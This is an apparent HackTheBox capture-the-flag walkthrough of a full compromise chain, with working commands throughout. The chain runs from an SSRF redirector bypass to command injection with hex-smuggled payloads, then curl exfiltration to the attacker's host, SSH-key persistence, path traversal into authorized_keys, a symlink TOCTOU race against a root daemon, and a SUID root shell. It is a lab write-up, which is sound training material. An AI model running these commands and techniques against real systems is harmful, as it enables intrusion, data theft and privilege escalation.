**Target:** `10.129.8.203` (HackTheBox Season 11 machine)
**Difficulty:** Insane · **OS:** Linux (Ubuntu 24.04)
**Date:** 2026-10-29

## Flags

| Flag | Value |
|---|---|
| `user.txt` (as `walter`) | `HTB{user_flag_redacted}` |
| `root.txt` | `HTB{root_flag_redacted}` |

**Chain in one line:**
blockchain PoW mining → VIP (≥10 coins) → SSRF via node tester → localhost-only admin panel → command injection in `ping_node` → shell as `walter` → smart-contract path traversal on `:5000` → shell as `hank` → TOCTOU race against root restore daemon → SUID root bash.

> **Note on instance versioning:** This box has been patched relative to the public writeups: the famous `http://0.0.0.0:PORT/` SSRF blocklist bypass was **blocked** on our instance (`Invalid URL or localhost!`). We bypassed it with our own external redirector (a 302 to `127.0.0.1`) — see Step 3. The `/var/restore_work` directory also had a **sticky bit** (`drwxrwxr-t`), which breaks the "atomic rename" swap from the writeups — we solved it with a **dangling symlink + home-directory swap** (Step 8, "Race v3").

---

## 1. Recon

```bash
nmap -Pn -p- --min-rate 1000 10.129.8.203
nmap -Pn -sV -sC -p 22,8080 10.129.8.203
```

```
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu
8080/tcp open  http    Werkzeug/3.1.3 Python/3.12.3
```

The web app is a blockchain-themed Flask app ("BlockSynergy"): wallets, mining, transactions, a VIP area, and a node-management feature. (Port 21335 appeared during scans as filtered/closed — it's a decoy; the real internal services live on loopback only.)

---

## 2. Wallet + mining to unlock VIP

The VIP area (`/dashboard/vip/nodes`) requires a wallet with `balance >= 10`.

### 2.1 Create and load a wallet

```bash
curl -s -c cookies.txt -X POST -F 'action=create' -F 'filename=wallet' \
  http://10.129.8.203:8080/dashboard/wallet -o wallet.json
# {"private_key": "...", "public_key": "..."}  (public_key = your address)

curl -s -b cookies.txt -c cookies.txt -X POST -F 'action=load' \
  -F 'file=@wallet.json;type=application/json' \
  http://10.129.8.203:8080/dashboard/wallet
```

### 2.2 The mining workflow (legitimate path)

`GET /mining_data` returns the chain, pending transactions, and difficulty (`00000`).
A block's hash is computed as:

```python
sha256(str(index) + previous_hash + timestamp + json.dumps(data) + str(nonce))
```

Mining = brute-force a nonce until the hash starts with `00000`. The block is submitted to
`POST /submit_block` as `{"address": <your pubkey>, "block": {...}}`.

**Two important behaviors discovered by testing:**
- A block may contain **at most 5 transactions** (6+ → `Not Added!`).
- Each accepted block issues a **5-coin reward transaction** to your address into the pending pool.
  To actually bank the coins you must mine a later block **containing that reward transaction**.

So: mine a block (any ≤5 pool txns) → your reward appears in `pending_transactions` →
mine another block including the reward (e.g. reward + 4 pool txns) → repeat until balance = 10.

*(A faster alternative documented in public writeups — forging a `Blockchain_Reward` transaction via
`POST /broadcast_transaction` — works on the unpatched box; we mined legitimately.)*

Miner used: `/tmp/work/htb-work/mine2.py` (multiprocessing, server-clock sync).

Verify: `GET /dashboard/info` → `Balance: 10`.

---

## 3. SSRF — the VIP node tester

The VIP page lets you register a "node URL" and test it. **Testing performs a server-side
`requests.get()` and reflects the raw response body** — an output-returning SSRF.

- `POST /dashboard/vip/nodes` with `action=register&node=<url>` → adds to the list
- `GET /nodes` → the list (index = position)
- `GET /dashboard/vip/nodes/test_node/<idx>` → server fetches the URL, returns the body

**The blocklist problem:** the register handler validates the hostname (`is_internal_address`,
which resolves names and blocks loopback): `127.0.0.1`, `localhost`, `0.0.0.0`, hex/dec IPs, `[::1]`
were all rejected on this instance with `Invalid URL or localhost!`.

**Our bypass:** the SSRF **follows redirects**. We run a tiny HTTP catcher on our VPN IP
(`10.10.14.1:8000`) that serves `302 → http://127.0.0.1:<port>/<path>`. The *registered* node URL
is our clean catcher URL; the server fetches it, gets the redirect, and follows it into loopback.
The final response body comes straight back through `test_node`.

Catcher (`httpcatch.py`) routes:
- `/p/<port>/<path...>` → `302 http://127.0.0.1:<port>/<path>`
- `/r?u=<urlencoded>` → `302 <url>` (arbitrary)
- everything else → 200 JSON (for self-tests)

This revealed the internal services:
- **`127.0.0.1:8080/admin`** — an admin panel, `403` from outside (gated on `remote_addr == 127.0.0.1`)
- **`127.0.0.1:5000`** — a "Smart Contract Development Server" (runs as `hank`)

Admin pages readable via SSRF: `/admin/blockchain`, `/admin/blockchain/view`,
`/admin/nodes/manage`, `/admin/nodes/add_node`, `/admin/txn/pending`, `/admin/txn/history`,
`/admin/system` (`?action=systeminfo` runs and returns host info — **GET-triggerable!**).

---

## 4. Command injection in `ping_node` → shell as `walter`

The admin node-management page has a "Ping" action. The handler:

```python
ip = extract_ip_from_url(target)     # naive: strips http(s)://, cuts at the first ':' or '/'
output = subprocess.check_output(f"ping -w 4{ip}", shell=True, ...)
```

It validates the **hostname** but passes the **userinfo** part of the URL (everything before `@`)
into a shell — a classic URL-parsing vs shell-parsing mismatch. The `ping -w 4<ip>` command
has no space between `4` and the extracted value, and the whole extraction lands in a shell string.

**Injection format:**

```
target = http://x;<COMMAND>;a@0.0.0.0:8080/
# the shell sees: ping -w 4x; <COMMAND>; a@0.0.0.0
```

Constraints discovered:
- The extractor cuts at the **first `:` or `/`**, so the injected command must not contain
  `:` or `/` (or it gets truncated).
- Spaces are fine via percent-encoding (they survive decoding), but the canonical trick is to
  **hex-encode the real command** and rebuild it on target:

```
<CMD> = echo${IFS}<hex-of-real-command>|xxd${IFS}-r${IFS}-p|sh
```

**Full exploit** (through the redirector SSRF so the dirty payload never hits the VIP validator —
the inject is percent-encoded inside the query string, decoded only at the admin handler):

1. Register node:
   `http://10.10.14.1:8000/p/8080/admin/nodes/manage?action=ping_node&target=<URL-ENCODED-INJECT>`
   where `INJECT = http://x;echo${IFS}<HEX>|xxd${IFS}-r${IFS}-p|sh;a@0.0.0.0:8080/`
2. Trigger `test_node/<idx>` → admin runs the ping → RCE as **`walter`**.

Time-based proof: injecting `$(sleep 5)` adds ~5 s.

Exfil over HTTP: the command
`curl -s -m3 "http://10.10.14.1:8000/PWN-$(id|base64 -w0)"`
shows the callback in the catcher log → `uid=1000(walter)`.

Automation: `/tmp/work/htb-work/exec.py '<command>'`

### Stable shell as walter

```bash
ssh-keygen -q -t ed25519 -N '' -f wkey
python3 exec.py "mkdir -p /home/walter/.ssh && echo '$(cat wkey.pub)' >> /home/walter/.ssh/authorized_keys && chmod 700 /home/walter/.ssh && chmod 600 /home/walter/.ssh/authorized_keys"
ssh -i wkey walter@10.129.8.203
cat /home/walter/user.txt    # -> HTB{user_flag_redacted}
```

---

## 5. Lateral to `hank` — smart-contract path traversal

Port 5000 (loopback, as `hank`) hosts the smart-contract dev server. Its contract engine builds
log file paths from attacker-controlled contract metadata with no sanitization:

```
logfile = f"/opt/staging/smart_contracts/logs/{log_file}"
```

A contract's `on_claim` "log" hook appends `log_content` to that path → arbitrary append as `hank`.
Point it at `hank`'s `authorized_keys`:

```bash
ssh-keygen -q -t ed25519 -N '' -f hankkey
```

`contract.json`:

```json
{
  "name": "debug",
  "owner": "Developer",
  "logic": {"claim": "allow"},
  "storage": {},
  "debug": "True",
  "hooks": {"on_claim": "log"},
  "__meta__": {
    "log_file": "../../../../home/hank/.ssh/authorized_keys",
    "log_content": {"on_claim": "\n<HANK_PUBKEY>\n"}
  }
}
```

From the **walter** shell (the dev server is loopback-only):

```bash
curl -s -c hc.cookies -b hc.cookies \
  -F 'action=upload_contract' \
  -F 'contract_file=@/tmp/hc.json;type=application/json' \
  http://127.0.0.1:5000/dashboard

curl -s -c hc.cookies -b hc.cookies --data 'action=contract_claim' \
  http://127.0.0.1:5000/dashboard
```

Then:

```bash
ssh -i hankkey hank@10.129.8.203
id    # uid=1001(hank) groups=1003(hank),1001(developers)
```

---

## 6. Root — TOCTOU race against the restore daemon

### 6.1 Recon (as hank)

- `restore.service` runs `/bin/bash /opt/backup/restore_daemon.sh` as **root** (Restart=always).
- `/opt/backup` = `root:sysadmins 770` (unreadable) — but `/proc/*/cmdline` is world-readable, so a
  pspy-style poller exposes everything the daemon runs.
- `/var/restore_work` = `root:developers` — **group `developers` (hank!) can write** — and
  `/opt/staging` is `hank:developers`.

Observed cycle after `touch /opt/staging/restore` (the trigger marker):

```
curl ftp://ftpuser:<pw>@127.0.0.1:15432/upload/_opt_staging.tar.gz -o /var/restore_work/_opt_staging.tar.gz
sha256sum /var/restore_work/_opt_staging.tar.gz     # verify
/bin/tar xvf /var/restore_work/_opt_staging.tar.gz -C /   # extract AS ROOT
```

The backup step (also root) tars `/opt/staging` and uploads it to the FTP each cycle.
Root's curl leaks the FTP credentials in argv (`ftpuser:[REDACTED]`).

**The vulnerability:** verify and extract open the archive **by pathname**, separately — a TOCTOU.
Swap the archive between the `sha256sum` open and the `tar` open → root extracts our payload.

### 6.2 The instance-specific twist: sticky bit

`/var/restore_work` is `drwxrwxr-t` — the sticky bit means hank **cannot rename/delete the
root-owned `_opt_staging.tar.gz`** (the writeups' plain `os.replace` fails with `EPERM` — verified).

**Solution — "race v3"** (`race_v3.py`):

1. The daemon checks whether the archive exists; if not it downloads it (following symlinks as root).
   Pre-create the entry as a **dangling symlink we own**:

   ```bash
   ln -s /home/hank/drop.tar.gz /var/restore_work/_opt_staging.tar.gz   # dangling!
   ```

   `os.path.exists()` → False (dangling) so the download runs; `curl -o` (as root) **follows the
   symlink** and writes the legitimate archive to `/home/hank/drop.tar.gz`.

2. Watch `/home/hank` with inotify. After the download closes (`IN_CLOSE_WRITE`), the next
   `IN_OPEN` on `drop.tar.gz` is the **`sha256sum`** — at that instant, swap the file:

   ```python
   os.unlink("/home/hank/drop.tar.gz")           # our home dir: no sticky restriction
   shutil.copy2("/home/hank/.evil-content.tar.gz", "/home/hank/drop.tar.gz")
   ```

   The hash already has its file descriptor (it read the legit bytes → passes), and the
   subsequent `tar` opens the pathname → resolves the symlink → **our evil archive**.

### 6.3 The malicious archive

```bash
mkdir -p /tmp/evil/opt/blocksynergy
cp /bin/bash /tmp/evil/opt/blocksynergy/rootshell
chmod 4755 /tmp/evil/opt/blocksynergy/rootshell
tar --owner=0 --group=0 --numeric-owner -czf /tmp/evil.tar.gz -C /tmp/evil opt/blocksynergy/rootshell
```

Trigger one cycle (`touch /opt/staging/restore`) with the watcher running. Result:

```
-rwsr-xr-x 1 root root  1446024 /opt/blocksynergy/rootshell
```

### 6.4 Root flag

```bash
/opt/blocksynergy/rootshell -p -c 'id; cat /root/root.txt'
# euid=0(root)
# HTB{root_flag_redacted}
```

---

## 7. Root causes (summary)

- **Balance trusted pending/unsigned transactions** — mining rewards could be forged/banked trivially.
- **SSRF blocklist by hostname string** — incomplete (short-form loopback bypass on the original box;
  our instance needed a redirector because `0.0.0.0` was patched, but the fetcher still followed redirects).
- **Validate-one-field, consume-another** — the admin ping validated the hostname but shelled the URL userinfo.
- **Path traversal in contract metadata** — `log_file` escaped the logs directory → `authorized_keys` write.
- **Verify-then-reopen by pathname** — root's restore verified an archive then extracted it by name
  from a group-writable (but sticky-bit-hardened) directory; we beat it with a symlink + fd-timing race.

## 8. Artifacts / scripts used

All in `/tmp/work/htb-work/` on the attack box:

| File | Purpose |
|---|---|
| `mine2.py` / `mine3.py` | PoW miner + block submitter (≤5 txns per block) |
| `oneshot.py`, `sweep.sh` | fresh-session SSRF probes |
| `httpcatch.py` | HTTP catcher + `/p/<port>/…` and `/r?u=…` redirector (SSRF bypass) |
| `rce.py`, `exec.py` | ping_node userinfo command injection + hex smuggling + exfil |
| `race_v3.py` | inotify TOCTOU watcher (dangling symlink + home swap) |
| `pspy.py` | /proc cmdline watcher (daemon analysis) |
| `wkey`, `hankkey` | SSH keys for walter / hank |
| `s.sh`, `h.sh` | SSH wrappers |

## 9. Cleanup (recommended)

The instance is now owned and dirty (SUID bash, SSH keys, stage files). To restore:

```bash
# as root (via rootshell):
/opt/blocksynergy/rootshell -p -c '
  rm -f /opt/blocksynergy/rootshell /opt/blocksynergy/restore /opt/staging/restore
  rm -f /var/restore_work/.evil-content.tar.gz /var/restore_work/_opt_staging.tar.gz
  rm -f /home/hank/drop.tar.gz /home/hank/.evil-content.tar.gz /home/hank/.ssh/authorized_keys
  rm -f /home/walter/.ssh/authorized_keys
  pkill -f pspy.py; pkill -f rw3.py; pkill -f rw2.py; pkill -f rw.py'
```
